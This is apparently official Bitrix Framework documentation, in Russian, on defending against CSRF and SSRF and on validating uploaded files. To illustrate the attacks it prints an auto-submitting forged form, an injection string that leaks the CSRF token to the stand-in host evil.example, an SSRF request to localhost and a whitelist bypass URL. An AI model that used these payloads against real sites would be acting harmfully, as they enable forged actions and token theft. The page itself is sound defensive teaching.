---
title: CSRF, SSRF и загрузка файлов
description: 'Защита от CSRF и SSRF в Bitrix Framework: CSRF-токены bitrix_sessid, SameSite cookie, префильтры контроллеров, запрет частных IP в HttpClient, проверка загружаемых файлов CFile::CheckFile и запрет скриптов в /upload.'
---

При CSRF-атаке нежелательный запрос выполняет браузер пользователя, при SSRF-атаке — сервер. От CSRF защищают CSRF-токены, атрибут SameSite и префильтры контроллеров, от SSRF — запрет запросов HTTP-клиента к частным IP-адресам. Загружаемые файлы проверяют методы `CFile::CheckFile()` и `CFile::CheckImageFile()`.

Эти средства нужны в трех случаях:

-  формы и AJAX-запросы меняют данные — защитите их от CSRF,

-  код запрашивает URL из пользовательского ввода — защитите его от SSRF,

-  обработчик принимает файлы от пользователей — проверьте размер, расширение и содержимое файла.

## CSRF-атака

Cross-Site Request Forgery, CSRF — межсайтовая подделка запроса. При этой атаке пользователь выполняет нежелательные действия на доверенном сайте, где он уже авторизован.

### Принцип CSRF-атаки

1. Пользователь авторизуется на сайте, например `site.example`.

2. Браузер сохраняет cookie авторизации.

3. Пользователь переходит на вредоносный сайт, например `evil.example`.

4. Сайт `evil.example` отправляет скрытую форму на `site.example`.

   ```html
   <form action="https://site.example/documents/delete" method="POST">
     <input type="hidden" name="id" value="15">
   </form>
   <script>document.forms[0].submit();</script>
   ```

   Форма отправляет запрос на удаление документа. Скрипт отправляет форму сразу после загрузки страницы, и запрос уходит от имени пользователя.

5. Браузер пользователя автоматически добавляет cookie авторизации.

6. `site.example` выполняет действие от имени пользователя.

## Как защититься от CSRF

Основная защита — CSRF-токен, атрибут SameSite для cookie дополняет ее. В действиях контроллеров токен проверяет префильтр `Csrf`.

### CSRF-токены

CSRF-токен — это секретное и непредсказуемое значение, которое сервер генерирует и передает пользователю. Страница передает токен в каждом запросе, который меняет данные. Сервер проверяет токен перед тем, как выполнить действие.

Bitrix Framework предоставляет функции для работы с токенами.

-  `bitrix_sessid(): string` — возвращает CSRF-токен, связанный с текущей сессией.

   **Пример.** Код выводит токен текущей сессии:

   ```php
   echo bitrix_sessid(); // feb8414592f24d96f6fd0c656e6ccd67
   ```

-  `bitrix_sessid_post($varname = 'sessid', $returnInvocations = false): string|int` — возвращает HTML-код скрытого поля формы с токеном. Параметр `$varname` задает имя поля, по умолчанию `sessid`. Параметр `$returnInvocations` оставьте со значением по умолчанию `false`, иначе функция вернет не поле, а число.

   **Пример.** Код выводит поле с токеном внутри формы:

   ```php
   <form method="POST" action="/action.php">
       <?= bitrix_sessid_post() ?>
   </form>
   ```

-  `bitrix_sessid_get($varname = 'sessid'): string` — возвращает строку параметра с токеном для GET-запроса. Используйте функцию, если действие меняет состояние через GET-запрос, например выход из системы. Добавьте результат к адресу после `?` или `&`.

   **Пример.** Код добавляет параметр с токеном к адресу GET-запроса:

   ```php
   $url = '/action.php?status=archived&' . bitrix_sessid_get();
   echo $url; // /action.php?status=archived&sessid=feb8414592f24d96f6fd0c656e6ccd67
   ```

   {% note info "" %}

   Выполняйте запросы на изменение состояния приложения методом POST. Передача токена через GET может привести к его раскрытию. Если необходимо использовать GET, после обработки запроса перенаправьте пользователя на адрес без CSRF-токена.

   {% endnote %}

-  `check_bitrix_sessid($varname = 'sessid'): bool` — проверяет, совпадает ли значение параметра запроса `$varname` или заголовка `X-Bitrix-Csrf-Token` с `bitrix_sessid()`. Возвращает `true`, если совпадает хотя бы одно из них, иначе `false`.

   **Пример.** Обработчик выполняет действие, только если токен совпал:

   ```php
   require($_SERVER['DOCUMENT_ROOT'] . '/bitrix/modules/main/include/prolog_before.php');

   if (check_bitrix_sessid())
   {
       // Токен совпал, можно выполнять действие
   }
   ```

   Скрипт-обработчик на отдельной странице подключает пролог сам: без него `check_bitrix_sessid()` и классы ядра не загружены, и проверка не выполнится.

Функция `BX.bitrix_sessid()` доступна на странице, где подключено [JS-ядро main.core](../ui/main-core.md), и возвращает то же значение, что `bitrix_sessid()` в PHP. Если ядро на странице отсутствует, загрузите его вызовом `\Bitrix\Main\UI\Extension::load('main.core')`.

В собственных AJAX-запросах передавайте токен из `BX.bitrix_sessid()` в параметре `sessid` или заголовке `X-Bitrix-Csrf-Token`. Для действий контроллеров используйте префильтры, как показано в разделе [Защита действий контроллеров](#controller-actions).

**Пример.** Код отправляет POST-запрос на `/action.php` и передает токен в заголовке `X-Bitrix-Csrf-Token`:

```js
const formData = new FormData();
formData.append('status', 'archived');

fetch('/action.php', {
    method: 'POST',
    headers: {
        'X-Bitrix-Csrf-Token': BX.bitrix_sessid(),
    },
    body: formData,
});
```

#### Как не допустить утечки токена

[HTML-инъекция](xss.md) может нарушить разметку и привести к утечке CSRF-токена.

**Пример.** Форма выводит значение `$injection` без экранирования, а токен стоит после поля:

```php
<form method="POST" action="/action.php">
    <input type="text" name="foo" value="<?= $injection ?>">
    <!-- CSRF-токен формы -->
    <?= bitrix_sessid_post() ?>
</form>
<script>
    var someVar = 'text';
</script>
```

Если пользователь передаст в `$injection` строку `"><img src='http://evil.example/?token=`, браузер получит такую разметку:

```html
<form method="POST" action="/action.php">
    <input type="text" name="foo" value=""><img src='http://evil.example/?token=">
    <!-- CSRF-токен формы -->
    <input type="hidden" name="sessid" id="sessid" value="feb8414592f24d96f6fd0c656e6ccd67" />
</form>
<script>
    var someVar = 'text';
</script>
```

Все, что идет после внедренной строки до следующей одинарной кавычки, станет частью адреса картинки на `evil.example`, в том числе токен. В примере такая кавычка стоит в строке `var someVar = 'text';`. Браузер может отправить этот адрес на `evil.example`, когда попытается загрузить картинку.

Главная защита — экранирование вывода. Выводите пользовательские данные в HTML через функцию `htmlspecialcharsbx()`. Функция заменяет `&`, `"`, `<` и `>` на `&amp;`, `&quot;`, `&lt;` и `&gt;`, и внедренная строка остается значением атрибута `value`.

Одинарные кавычки функция по умолчанию не заменяет, поэтому заключайте значения атрибутов в двойные кавычки или передайте вторым аргументом `ENT_QUOTES`. Правила экранирования для разных контекстов описаны в статье [XSS](xss.md).

**Пример.** Форма выводит значение `$injection` через `htmlspecialcharsbx()`:

```php
<form method="POST" action="/action.php">
    <input type="text" name="foo" value="<?= htmlspecialcharsbx($injection) ?>">
    <?= bitrix_sessid_post() ?>
</form>
```

Для строки из примера выше браузер получит поле, разметка которого не нарушена:

```html
<input type="text" name="foo" value="&quot;&gt;&lt;img src='http://evil.example/?token=">
```

Дополнительная мера — выводить токен первым полем формы. Строка, внедренная в поле после токена, не захватит его в адрес картинки.

**Пример.** Токен стоит первым полем формы:

```php
<form method="POST" action="/action.php">
    <?= bitrix_sessid_post() ?>
    <input type="text" name="foo" value="<?= htmlspecialcharsbx($injection) ?>">
</form>
```

Внедренный JavaScript получит токен независимо от расположения поля. Скрипту доступны все элементы DOM.

### SameSite {#samesite}

Атрибут cookie SameSite указывает браузеру, отправлять ли cookie в межсайтовых или внутрисайтовых запросах. Атрибут частично защищает от CSRF.

Задать атрибут SameSite можно четырьмя способами:

-  через функцию `setcookie()`:

   ```php
   setcookie('cookie_name', 'cookie_value', ['samesite' => 'Strict']);
   ```

-  через метод `setSameSite()` объекта `Bitrix\Main\Web\Cookie` и метод [`HttpResponse::addCookie()`](../api-reference/main/http-response/add-cookie.md):

   ```php
   use Bitrix\Main\Application;
   use Bitrix\Main\Web\Cookie;

   $cookie = new Cookie('cookie_name', 'cookie_value');
   $cookie->setSameSite(Cookie::SAME_SITE_STRICT); // или SAME_SITE_LAX, SAME_SITE_NONE
   $context = Application::getInstance()->getContext();
   $context->getResponse()->addCookie($cookie);
   ```

-  через ключ `samesite` секции `cookies` в файле `/bitrix/.settings.php`. Значение действует для всех объектов `Bitrix\Main\Web\Cookie`, у которых не вызван `setSameSite()`:

   ```php
   'cookies' => [
       'value' => [
           'secure' => false,
           'http_only' => true,
           'samesite' => 'Lax',
       ],
       'readonly' => false,
   ],
   ```

   Остальные ключи секции и значения по умолчанию описаны в статье [Cookie](../framework/cookies.md).

-  через параметр `session.cookie_samesite` в настройках PHP. Параметр задает атрибут для cookie сессии PHP, на которую секция `cookies` в `/bitrix/.settings.php` не действует. [Сканер проактивной защиты](proactive-security.md) считает безопасными пустое значение, `Lax` и `Strict`, а `None` — только вместе с включенным `session.cookie_secure`.

   **Пример.** Строка `php.ini` задает атрибут `Lax` для cookie сессии PHP:

   ```ini
   session.cookie_samesite = "Lax"
   ```

Атрибут SameSite может принимать следующие значения:

-  `None` — браузер не ограничивает отправку cookie,

-  `Strict` — браузер отправляет cookie только в запросах с того же сайта и не передает их при переходе с другого сайта,

-  `Lax` — браузер передает cookie при переходе с другого сайта безопасными HTTP-методами и не передает их в межсайтовых запросах небезопасными методами и при загрузке вложенных ресурсов.

Для значения `None` браузеры требуют атрибут `Secure`. В объекте `Bitrix\Main\Web\Cookie` атрибут задает метод `setSecure(true)`.

Выберите `Strict` или `Lax` по типу сайта:

-  `Lax` — для сайтов, куда пользователи приходят по внешним ссылкам, например интернет-магазинов. С этим значением браузер отправляет cookie в большем числе межсайтовых запросов. Защиту можно обойти через GET-запросы, которые меняют данные, и клиентские перенаправления.

-  `Strict` — для приложений, где переход с другого сайта не должен передавать cookie авторизации, например панелей управления. Если пользователь авторизовался на сайте, а затем открыл его по ссылке с другого сайта, браузер не отправит cookie, и пользователь окажется неавторизованным.

### Защита действий контроллеров {#controller-actions}

Префильтры [контроллера](../framework/controllers.md) проверяют запрос до запуска AJAX-действия. Каждый фильтр выполняет отдельную проверку:

-  `Authentication` — требует входа пользователя на сайт,

-  `HttpMethod` — ограничивает допустимые HTTP-методы,

-  [`Csrf`](../api-reference/main/engine/action-filter/csrf/index.md) — проверяет токен функцией `check_bitrix_sessid()` и блокирует действие, если токен не совпал.

Сигнатура конструктора фильтра `Csrf` — `__construct(bool $enabled = true, string $tokenName = 'sessid', bool $returnNew = true)`. Аргумент `$enabled` включает проверку, `$tokenName` задает имя параметра с токеном, `$returnNew` разрешает передать в ответе актуальный токен. Если поле токена называется иначе, например `bitrix_sessid_post('token')`, передайте имя вторым аргументом — `new Csrf(true, 'token')`.

Если префильтр заблокировал действие, контроллер не запускает его и возвращает JSON со статусом `error`. Фильтр `Csrf` добавляет в массив `errors` ошибку с кодом `invalid_csrf`. Если аргумент `$returnNew` равен `true`, фильтр передает актуальный токен сессии в поле `customData.csrf` ошибки и в заголовке ответа `X-Bitrix-New-Csrf`. Ответ приходит с HTTP-статусом `200`, поэтому проверяйте массив `errors` в теле ответа, а не свойство `response.ok`. Формат ответа описан в разделе [Ответ при блокировке](../framework/pre-post-filters.md#blocked-response).

**Пример.** Ответ на POST-запрос без токена:

```json
{
    "status": "error",
    "data": null,
    "errors": [
        {
            "message": "Invalid csrf token",
            "code": "invalid_csrf",
            "customData": {
                "csrf": "feb8414592f24d96f6fd0c656e6ccd67"
            }
        }
    ]
}
```

Стандартный набор префильтров контроллера уже включает фильтры `Authentication`, `HttpMethod` и `Csrf` и разрешает методы `GET` и `POST`. Для действия, которое меняет данные, оставьте только `POST`. Ключ `prefilters` в `configureActions()` заменяет набор по умолчанию, поэтому перечислите в нем все необходимые проверки.

Если `Csrf` не указан, но есть `HttpMethod` с `POST`, контроллер добавит `Csrf` для POST-запросов. Подробнее — [Фильтры по умолчанию](../framework/pre-post-filters.md#default-filters).

Чтобы изменить набор по умолчанию, не перечисляя его целиком, используйте ключи `+prefilters` и `-prefilters`. Ключ `+prefilters` добавляет фильтры к набору, ключ `-prefilters` удаляет из набора фильтры указанных классов. Если передать в `-prefilters` класс `Csrf::class`, контроллер не проверяет токен для этого действия. Подробнее — [Дополняющие и вычитающие фильтры](../framework/pre-post-filters.md#filter-modifiers).

**Пример.** Действие `save` принимает только POST-запросы от авторизованного пользователя с корректным CSRF-токеном:

```php
namespace My\Content\Infrastructure\Controller\Ajax;

use Bitrix\Main\Engine\ActionFilter\Authentication;
use Bitrix\Main\Engine\ActionFilter\Csrf;
use Bitrix\Main\Engine\ActionFilter\HttpMethod;
use Bitrix\Main\Engine\Controller;

final class Settings extends Controller
{
    public function configureActions()
    {
        return [
            'save' => [
                'prefilters' => [
                    new Authentication(),
                    new HttpMethod([HttpMethod::METHOD_POST]),
                    new Csrf(),
                ],
            ],
        ];
    }

    public function saveAction()
    {
        // Проверьте права пользователя на изменяемые данные перед сохранением
    }
}
```

Фильтр `Authentication` проверяет только вход пользователя. Проверяйте права на конкретные данные отдельно в действии. Ни фильтр, ни токен эту проверку не заменяют.

Метод `BX.ajax.runAction()` передает токен сам, поэтому `sessid` в данных вызова не нужен. При ошибке `invalid_csrf` метод один раз повторяет запрос с новым токеном. Как вызвать действие из JavaScript, читайте в статье [Контроллеры](../framework/controllers.md#http-ajax).

Класс контроллера лежит в пространстве имен из ключа `defaultNamespace` файла `.settings.php` модуля. В примере это `\My\Content\Infrastructure\Controller\Ajax`, поэтому метод `saveAction()` класса `Settings` вызывается по идентификатору `my:content.Settings.save`.

**Пример.** Код вызывает действие `save` контроллера `Settings` из учебного модуля `my.content`. Если ответ пришел со статусом `error`, метод `BX.ajax.runAction()` отклоняет промис, и обработчик `catch` получает ответ с массивом `errors`:

```js
BX.ajax.runAction('my:content.Settings.save', {
    data: {
        mode: 'compact',
    },
})
    .then((response) => {
        console.log(response.data);
    })
    .catch((response) => {
        console.error(response.errors);
    });
```

В собственных запросах через `fetch` обработайте эту ошибку сами. Возьмите новый токен из поля `customData.csrf` или заголовка `X-Bitrix-New-Csrf`, сохраните его вызовом `BX.message({bitrix_sessid: token})` и повторите запрос.

**Пример.** Функция `saveSettings()` отправляет POST-запрос к действию `my:content.Settings.save` по адресу `/bitrix/services/main/ajax.php`. Этот же адрес использует `BX.ajax.runAction()`. Если ответ содержит ошибку `invalid_csrf`, функция сохраняет новый токен и повторяет запрос один раз:

```js
async function saveSettings(formData, isRetry = false)
{
    const response = await fetch('/bitrix/services/main/ajax.php?action=my:content.Settings.save', {
        method: 'POST',
        headers: {
            'X-Bitrix-Csrf-Token': BX.bitrix_sessid(),
        },
        body: formData,
    });
    const result = await response.json();

    const csrfError = result.errors?.find((error) => error.code === 'invalid_csrf');
    if (!isRetry && csrfError?.customData?.csrf)
    {
        BX.message({ bitrix_sessid: csrfError.customData.csrf });

        return saveSettings(formData, true);
    }

    return result;
}
```

Фильтр `Csrf` проверяет вызовы [контроллера](../api-reference/main/engine/controller/index.md) через `BX.ajax.runAction()` и через HTTP-маршрут. Маршрут на замыкание не вызывает контроллер и не запускает префильтры. Если замыкание меняет данные, проверьте токен функцией `check_bitrix_sessid()`. Как подключить файл маршрутов, читайте в статье [Роутинг](../framework/routing.md#enable-routing).

**Пример.** Файл маршрутов `/local/routes/web.php` описывает маршрут на замыкание. Маршрут принимает POST-запрос и проверяет токен перед изменением данных. Массив, который возвращает замыкание, система отправляет клиенту в формате JSON:

```php
use Bitrix\Main\Routing\RoutingConfigurator;

return static function (RoutingConfigurator $routes)
{
    $routes->post('/documents/archive', static function ()
    {
        if (!check_bitrix_sessid())
        {
            return ['status' => 'error'];
        }

        // Проверьте права пользователя и измените данные

        return ['status' => 'ok'];
    });
};
```

Настройки и способы подключения фильтров описаны в статье [Пре- и постфильтры](../framework/pre-post-filters.md).

## SSRF-атака

Server-Side Request Forgery, SSRF — подделка серверных запросов. При этой атаке сервер отправляет запросы по адресу из входных данных.

**Пример.** Код передает HTTP-клиенту адрес из параметра `uri` без проверки и выводит ответ:

```php
use Bitrix\Main\Web\HttpClient;

$http = new HttpClient();
print_r($http->get($_GET['uri']));
```

Если передать в параметре `uri` адрес внутреннего сервиса, например `http://127.0.0.1:1337/`, сервер отправит запрос к нему. Служба на этом порту закрыта для внешней сети, но доступна серверу. Через такие запросы можно сканировать внутреннюю сеть и обращаться к закрытым службам.

## Как защититься от SSRF

Запретите серверу запросы к внутренним ресурсам встроенными средствами Bitrix Framework.

### Запретить запросы к частным IP

В [HTTP-клиенте](../advanced/http-client.md) параметр `privateIp` по умолчанию равен `true`, поэтому запросы к частным IP-адресам разрешены. Если URL получен из пользовательского ввода, запретите доступ к частным адресам одним из двух способов:

-  передайте ключ `privateIp` в массиве параметров конструктора — `new HttpClient(['privateIp' => false])`,

-  вызовите метод [`setPrivateIp(false)`](../api-reference/main/web/http-client/set-private-ip.md) до отправки запроса.

С запретом HTTP-клиент проверяет IP-адрес, в который разрешается имя хоста, и не отправляет запрос на частные и зарезервированные адреса. Среди них такие диапазоны IPv4:

-  `0.0.0.0`–`0.255.255.255` — адреса текущей сети, в том числе `0.0.0.0`,

-  `127.0.0.0`–`127.255.255.255` — адреса локального интерфейса, в том числе `127.0.0.1`,

-  `10.0.0.0`–`10.255.255.255`, `172.16.0.0`–`172.31.255.255` и `192.168.0.0`–`192.168.255.255` — адреса локальных сетей,

-  `169.254.0.0`–`169.254.255.255` — локальные адреса канала.

Проверка повторяется для каждого перенаправления, поэтому редирект на частный адрес тоже не выполнится. При блокировке метод `get()` возвращает `false`, а метод [`getError()`](../api-reference/main/web/http-client/get-error.md) — массив ошибок с ключом `PRIVATE_IP`.

**Пример.** Код запрещает HTTP-клиенту запросы к частным IP и отправляет запрос по адресу из параметра `uri`:

```php
use Bitrix\Main\Web\HttpClient;

$http = new HttpClient();
$http->setPrivateIp(false); // Запрет запросов к частным IP

$response = $http->get($_GET['uri']);
if ($response === false)
{
    $errors = $http->getError(); // Например, ['PRIVATE_IP' => 'Resolved IP is incorrect or private: 127.0.0.1']
}
```

### Загрузить изображение по URL {#image-by-url}

Метод `CFile::MakeFileArray()` формирует массив с описанием файла в формате `$_FILES` с ключами `name`, `size`, `type` и `tmp_name`. Если адрес начинается с `http://` или `https://`, метод скачивает файл HTTP-клиентом с запретом частных IP. Если файл получить не удалось, метод возвращает `null` или массив без ключа `tmp_name`, поэтому проверяйте наличие этого ключа.

Принимайте только URL со схемами `http` и `https` и проверяйте хост по списку разрешенных до вызова `CFile::MakeFileArray()`.

{% note warning "" %}

Не передавайте в `CFile::MakeFileArray()` произвольное значение из запроса, поскольку метод принимает также локальные пути и идентификаторы файлов. Например, вызов `CFile::MakeFileArray('1')` вернет описание файла с идентификатором `1` из файлового хранилища, а `CFile::MakeFileArray('/etc/hostname')` — описание локального файла сервера.

{% endnote %}

**Пример.** Код принимает адрес изображения из поля `imageUrl` и передает его в `CFile::MakeFileArray()`, только если схема — `http` или `https`, а хост есть в списке разрешенных:

```php
$url = (string)($_POST['imageUrl'] ?? '');
$allowedHosts = ['example.org', 'img.example.org'];

$parts = parse_url($url);
if (
    !is_array($parts)
    || !in_array(strtolower($parts['scheme'] ?? ''), ['http', 'https'], true)
    || !in_array(strtolower($parts['host'] ?? ''), $allowedHosts, true)
    || isset($parts['user'])
    || isset($parts['pass'])
)
{
    // Адрес не прошел проверку
    return;
}

$file = CFile::MakeFileArray($url);
if (!is_array($file) || empty($file['tmp_name']))
{
    // Обработка ошибки загрузки файла
    return;
}
```

Проверка `user` и `pass` закрывает обход списка через обратную косую черту. Функция `parse_url()` считает хостом адреса `https://evil.example\@example.org/` значение `example.org`, а именем пользователя — `evil.example\`. Метод `CFile::MakeFileArray()` перед скачиванием заменяет `\` на `/`, и запрос уходит на `evil.example`.

Корректность скачанного изображения проверьте методом `CFile::CheckImageFile()`, как описано в разделе [Проверить изображение](#check-image).

## Безопасная загрузка файлов {#file-upload}

Перед сохранением загруженного файла проверьте права пользователя и CSRF-токен. Ограничьте размер файла и разрешите только расширения, необходимые для задачи. Проверки в браузере дополните серверными проверками.

### Проверить размер и расширение

Метод `CFile::CheckFile($arFile, $intMaxSize = 0, $mimeType = false, $strExt = false)` проверяет размер, расширение и MIME-тип файла. Аргументы в порядке передачи:

-  `$arFile` — массив файла в формате `$_FILES`, обязательный,

-  `$intMaxSize` — максимальный размер в байтах, по умолчанию `0`,

-  `$mimeType` — начало MIME-типа строкой или массив таких строк, например `'image/'`, по умолчанию `false`,

-  `$strExt` — разрешенные расширения без точек через запятую, например `'pdf,docx'`, по умолчанию `false`.

Значение `0` в `$intMaxSize` и `false` в `$mimeType` или `$strExt` отключают соответствующую проверку.

Метод возвращает пустую строку при успешной проверке и строку с ошибкой при нарушении ограничений. Если поле `name` массива файла пустое, метод возвращает пустую строку без проверок. Поэтому до вызова `CFile::CheckFile()` проверьте, что файл передан и поле `name` не пустое.

Если передать `$mimeType`, метод сравнивает его с полем `type` массива файла. При загрузке через форму браузер передает это значение, поэтому оно не подтверждает содержимое файла. Для изображений дополнительно вызывайте `CFile::CheckImageFile()`, который проверяет данные изображения и его размеры. Аргументы и результат метода описаны в разделе [Проверить изображение](#check-image).

**Пример.** Фрагмент обработчика после проверки прав проверяет CSRF-токен, принимает один PDF-файл из поля `document` размером до 5 Мб и сохраняет его в поддиректорию `my.module`:

```php
// Проверьте права пользователя на изменяемые данные

if (!check_bitrix_sessid())
{
    // Токен не совпал, действие не выполняем
    return;
}

$file = $_FILES['document'] ?? null;
if (
    !is_array($file)
    || !isset($file['name'], $file['tmp_name'], $file['size'], $file['error'])
    || !is_string($file['name'])
    || $file['name'] === ''
    || !is_string($file['tmp_name'])
    || !is_int($file['size'])
    || $file['error'] !== UPLOAD_ERR_OK
    || !is_uploaded_file($file['tmp_name'])
)
{
    // Обработка отсутствующего файла или ошибки загрузки
    return;
}

$error = CFile::CheckFile($file, 5 * 1024 * 1024, false, 'pdf');
if ($error !== '')
{
    // Обработка ошибки проверки файла
    return;
}

$fileId = CFile::SaveFile($file, 'my.module');
if ($fileId === false)
{
    // Обработка ошибки сохранения файла
    return;
}

// Сохраните $fileId в данных своего объекта
```

Список `'pdf'` в четвертом аргументе разрешает только расширение PDF. Успешная проверка расширения не подтверждает формат и безопасность содержимого документа. Если обработчик разбирает документ, проверяйте его формат средствами используемого обработчика.

Метод `CFile::SaveFile($arFile, $strSavePath)` сохраняет файл в поддиректорию `$strSavePath` директории загрузок и регистрирует его в файловом хранилище. Метод возвращает целочисленный идентификатор файла или `false` при ошибке. Аргументы метода и привязка файла к модулю описаны в разделе [Как работать с файлами](../get-started/directory-structure.md#working-with-files) статьи «Структура директорий».

### Проверить изображение {#check-image}

Метод `CFile::CheckImageFile($arFile, $iMaxSize = 0, $iMaxWidth = 0, $iMaxHeight = 0)` проверяет расширение, MIME-тип и данные изображения, а также его размеры. Аргументы в порядке передачи:

-  `$arFile` — массив файла в формате `$_FILES`, обязательный,

-  `$iMaxSize` — максимальный размер файла в байтах, по умолчанию `0`,

-  `$iMaxWidth` — максимальная ширина изображения в пикселях, по умолчанию `0`,

-  `$iMaxHeight` — максимальная высота изображения в пикселях, по умолчанию `0`.

Значение `0` отключает соответствующее ограничение.

Метод возвращает:

-  `null` — изображение прошло проверку,

-  строку с текстом ошибки — изображение не прошло проверку, например `Неверный тип файла`, если поле `type` массива файла не начинается с `image/`, или `Файл не является графическим.<br>`, если файл с расширением `.jpg` не содержит изображения. Текст ошибки зависит от языка сайта, поэтому не сравнивайте его со строкой,

-  пустую строку — поле `name` пустое, и метод не проверяет файл.

Поэтому сравнивайте результат с `null` строгим сравнением `===`.

**Пример.** Код получает изображение с заранее заданного адреса и проверяет, что файл не больше 5 Мб, а изображение не больше 2000 × 2000 пикселей:

```php
$file = CFile::MakeFileArray('https://example.org/image.jpg');
if (is_array($file) && !empty($file['tmp_name']))
{
    $error = CFile::CheckImageFile($file, 5 * 1024 * 1024, 2000, 2000);
    if ($error === null)
    {
        // Изображение прошло проверку, можно продолжать
    }
    else
    {
        // Обработка ошибки проверки изображения
    }
}
else
{
    // Обработка ошибки загрузки файла
}
```

### Запретить исполнение скриптов в /upload {#upload-no-scripts}

Настройте веб-сервер так, чтобы он не исполнял PHP и другие скрипты в `/upload` и его поддиректориях. Для nginx задайте ограничения в конфигурации сервера, поскольку он не обрабатывает `.htaccess`: запросы к файлам из `/upload` не должны передаваться на выполнение в PHP.

Для Apache задайте запрет в конфигурации виртуального хоста и отключите в `/upload` обработку `.htaccess`. Загруженный файл `.htaccess` может изменить настройки Apache и разрешить выполнение скриптов в директории загрузок.

1. Найдите все файлы `.htaccess` в директории загрузок и просмотрите их содержимое. Выполните команду из корня сайта:

   ```bash
   find ./upload -type f -name '.htaccess' -print -exec cat {} \;
   ```

2. Перенесите необходимые правила из проверенных файлов в конфигурацию виртуального хоста.

3. Запретите обработку `.htaccess` и доступ к исполняемым файлам в директории загрузок. Для Apache 2.4 добавьте в конфигурацию виртуального хоста такие правила, заменив `/home/bitrix/www` на путь к корню сайта:

   ```apache
   <Directory "/home/bitrix/www/upload">
       AllowOverride None
       AllowOverrideList None

       <FilesMatch "(?i)\.(php[0-9]*|phtm|phtml|pl|asp|aspx|cgi|dll|exe|shtm|shtml|fcg|fcgi|fpl|asmx|pht|py|psp|rb|var)(\.|$)">
           Require all denied
       </FilesMatch>
   </Directory>

   <Directory "/home/bitrix/www/upload/support/not_image">
       Require all denied
   </Directory>
   ```

   Второй блок `<Directory>` закрывает доступ к вложениям обращений модуля Техподдержка, которые не являются изображениями. Без него после `AllowOverride None` перестанет действовать `.htaccess` модуля, который закрывает эту директорию.

   Добавьте в перечень расширения всех обработчиков, которые настроены на сервере. Подробнее о запрете обработки `.htaccess` читайте в [документации Apache](https://httpd.apache.org/docs/2.4/mod/core.html#allowoverride).

Проверяйте расширения при загрузке, даже если веб-сервер не исполняет скрипты в `/upload`. Список разрешенных расширений и настройки веб-сервера защищают разные этапы работы с файлом.
